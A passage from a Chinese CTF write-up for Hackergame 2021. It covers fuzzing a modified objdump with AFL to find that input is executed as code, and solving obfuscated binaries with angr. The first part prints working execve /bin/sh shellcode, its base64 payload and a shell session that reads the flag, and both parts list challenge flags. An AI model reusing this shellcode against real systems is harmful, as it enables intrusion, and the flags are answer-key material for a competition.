小 A 还把这个程序公开出来放在网上，方便没有电脑的人使用。
小 E 很不服气，找到了你希望能够帮她找到这个漏洞。
小 A 提供了三个文件，文件下载。

objdump_afl 使用了 afl-gcc [注 3] 进行编译，objdump 使用 gcc 进行编译。两者的编译优化开关从 -O1 和 -O2 的优化 Pass 随机挑选了一半打开。fuzz_in.tar.gz 为提供的示例输入，生成方式为

```python
import random

for i in range(10):
    with open('fuzz_in/seed_{}'.format(i), 'wb') as f:
        f.write(''.join([chr(random.randint(0, 127))
                for _ in range(128)]).encode())
```

objdump 可以被应用在各种目标文件上，其调用方式为

objdump -d payload_file
如 objdump -d /usr/bin/ls

```bash
/usr/bin/ls:     file format elf64-x86-64

Disassembly of section .init:

0000000000004000 <.init>:
    4000:       f3 0f 1e fa             endbr64
    4004:       48 83 ec 08             sub    $0x8,%rsp
    4008:       48 8b 05 c9 ef 01 00    mov    0x1efc9(%rip),%rax        # 22fd8 <__gmon_start__>
...
```

注 1：引自 Wiki：GNU Binary Utilities 或 binutils 是一整套的编程语言工具程序，用来处理许多格式的目标文件。

注 2：引自 Wiki：objdump 是在类 Unix 操作系统上显示关于目标文件的各种信息的命令行程序。例如，它可用作反汇编器来以汇编代码形式查看可执行文件。它是 GNU Binutils 的一部分，用于在可执行文件和其他二进制数据上进行精细粒度控制。

注 3：参考：[AFL](https://github.com/google/AFL)

注 4：经过测试，在一台主频为 3.00 GHz 的机器（Intel® Xeon® Gold 6248R CPU @ 3.00GHz）上（AFL 无法利用多核），大约 15 分钟以内即可以生成触发 bug 的测试用例，通过调整参数可以更快。

注 5：在使用 AFL 时如果遇到无法正常执行的情况，可以考虑添加 -m none 的参数。

注 6：在与题目平台进行交互时，使用 base64 的方式进行传递文件而非上传文件。

[题目附件](https://github.com/USTC-Hackergame/hackergame2021-writeups/blob/master/official/fzuu/src/fzuu.zip)

进入注三所指向的网址，可以看到什么是 AFL：american fuzzy lop，简单来说就是通过编译时插桩、分支检测等方式寻找程序的漏洞，对于这道题，我们用其所给的跑一下。

最开始用的参数有问题，fuzz 了好几个小时都没有能用的 payload，最后才发现我把 `-d` 写成了 `-a`……

```bash
$ afl-fuzz -i fuzz_in/ -o found ./objdump_afl -d @@
```

私以为这个界面真帅：

![](./images/08.webp)

再一段时间的运行之后，我们发现了这样一个 payload:

```bash
$ ./objdump -d ./found/fuzzer5/crashes/id\:000000\,sig\:04\,src\:000063+000073\,op\:splice\,rep\:2
Illegal instruction

$ xxd ./found/fuzzer5/crashes/id\:000000\,sig\:04\,src\:000063+000073\,op\:splice\,rep\:2
00000000: 5331 3030 3030 30ff ffff ffff 7fff ff7b  S100000........{
```

于是使用 gdb 调试，看看发生了什么，在崩溃处：

```bash
 RIP  0x7fffffffced2 ◂— 0x7bffff7fffffffff
───────────────────[ DISASM ]───────────────────
Invalid instructions at 0x7fffffffced2
```

于是意识到，程序将我们的输入从第八字节开始直接执行了，于是直接从[shell-strom](http://shell-storm.org/shellcode/)上找个`shellcode`，拼接后执行：

```python
from base64 import b64encode
code = b'S100000\xff1\xc0H\xbb\xd1\x9d\x96\x91\xd0\x8c\x97\xffH\xf7\xdbST_\x99RWT^\xb0;\x0f\x05'
open('exp.1.bin','wb').write(code)
print(b64encode(code))
```

测试执行：

```bash
┌──(user㉿GZTime-LAPTOP)-[/mnt/…/CTF/hackergame2021/fzuu]
└─$ ./objdump -d exp.1.bin
$ ls
exp.1.bin  exp.bin objdump  objdump.i64  objdump_afl
```

直接获取 `shell`，于是上传：

```bash
Input your payload in base64: UzEwMDAwMP8xwEi70Z2WkdCMl/9I99tTVF+ZUldUXrA7DwU=
ls
bin
flag.txt
lib
lib32
lib64
libx32
main.sh
objdump
cat flag.txt
flag{FuZzlng_Ls_uSeFuI_IN_Testing_e444e963fe}
```

**`flag{FuZzlng_Ls_uSeFuI_IN_Testing_e444e963fe}`**

## 超 OI 的 Writeup 模拟器

书接上回，Hackergame 2020 圆满落幕后，各路选手纷纷好评：

> 选手 C：又是一年 Hackergame，题目依然高质量，依然对萌新友好，各种梗也依然玩得飞起。
> 选手 G：有一些很有趣的题目，但是可能需要一些基础。(虽然数理模拟器真的不是什么好回忆)
> 选手 S：我有一个绝妙的解法，可惜我号太少，说不出来！

出题人正沉浸在这些有趣的反馈中，突然注意到群里的一条新消息：

选手 M：纯萌新，不懂就问，只有我读不懂某位高排名选手 Writeup 中的 C++ 代码吗？

古道热肠的出题人迅捷而准确地定位到了选手 M 口中的 Writeup 代码。定睛一看，其中充斥着各样精妙繁复的宏定义与模板类（此等混淆传闻只曾在 OI 竞赛中出现过）。不过，身为一名成熟的 Hackergame 出题人，当年即使面对着 IOCCC 的获奖代码，也未尝有丝毫的慌乱。于是在一阵紧促的键盘敲击声后，出题人熟练地把 Writeup 中的代码下载编译，并成功用 IDA 打开。

只可惜——

“这是怎么一回事？”，出题人想，把眼睛睁得有碗口那么大。

“我什么算法也看不懂！”但是他不敢把这句话说出来。

群里的那位选手 M 还在请求群友能够为其答疑解惑，同时问道，条件跳转是不是很精致，循环是不是很漂亮。

这位可怜的出题人眼睛越睁越大，可是他还是看不懂其中的算法，因为的确看不懂。

“我的老天爷！”他想。“难道我也是一个萌新吗？我从来没有怀疑过我自己。我决不能让人知道这件事。难道我不是一个称职的出题人吗？不成；我决不能让人知道我看不懂这个算法。”

于是出题人定了定神，假装读懂了代码之后，在群里耐心地回复了选手 M：

> 确实只有萌新才读不懂。

抢在萌新继续追问之前，出题人赶紧劝道：

> 当然，要读懂 OI 选手撰写的 Writeup 可是需要相当水准的，绝非一朝一夕之功。授人以鱼不若授人以渔，如此这般，明年的 Hackergame 2021，就由本出题人亲手打造一款模拟 OI 选手 Writeup 风格的代码混淆器。请君且闭关修练一年，待到彼时，神功大成，如若能够通过模拟器的测试，回头再来参悟这篇代码，方才有丝毫读懂的可能啊。

好在这位萌新从谏如流：

> 善。

出题人长舒一口气，瘫进躺椅，闭上眼睛开始构思自己明年的出题计划。

[题目环境](https://github.com/USTC-Hackergame/hackergame2021-writeups/tree/master/official/%E8%B6%85%20OI%20%E7%9A%84%20Writeup%20%E6%A8%A1%E6%8B%9F%E5%99%A8/src)

~~好欸，我上电视了~~，成功被出题人引用了 hhhhh

这次我的确没有做两小时了（逃，虽然二进制还是不够强，没做出来第三问 orz，既然做了自动化，前两问就一起解了。

先用 IDA 打开分析，发现不论是哪个函数的输入都会被存入两个 `int64` 中，在传递进入函数时候的寄存器操作是一样的：

![](./images/09.webp)

0.bin

![](./images/10.webp)

1.bin

因此这一部分的特征是相同的，有着相同的十六进制编码，因此我们可以以此确定 `call magic_function` 的具体地址。

即可以搜索：`488b45f04883c008488B10488B45F048` 确定地址偏移量，而我们用 `angr` 的分析操作也就从这里开始。

如果你不知道 `angr` 是什么，可以先行搜索一下。而利用它，我们可以将两个寄存器的值设置为要求解的对象，并且对输出限制，使其自动求解。

```python
# get the address of `call magic_function`
def get_addr(file):
    bin_ = open(file, 'rb').read()
    return bin_.find(bytes.fromhex('488b45f04883c008488B10488B45F048')) + 24

def succ(state):
    return b'Correct' in state.posix.dumps(1)

def fail(state):
    return b'Wrong' in state.posix.dumps(1)
```

进行自动求解：

```python
def solve(file):
    start = base + get_addr(file)

    p = angr.Project(file)

    init = p.factory.blank_state(addr = start)

    code1 = claripy.BVS('code1', 64)
    code2 = claripy.BVS('code2', 64)

    init.regs.rsi = code1
    init.regs.rdi = code2

    sim = p.factory.simgr(init)
    sim.explore(find=succ, avoid=fail)

    if len(sim.found) > 0:
        res = sim.found[0]
        a = res.solver.eval(code1)
        b = res.solver.eval(code2)
        result = bytes.fromhex(hex(a)[2:] + hex(b)[2:])[::-1]
        return result
    return 'Error!'
```

以此传入文件，就可以自动求解了，自动化真好，可以躺平了！

**`flag{ESREVER_6224fc5dc9b92d57}`**

**`flag{Half_Bl00d_Automata_f2b40c2602965ee1}`**

---

THE END
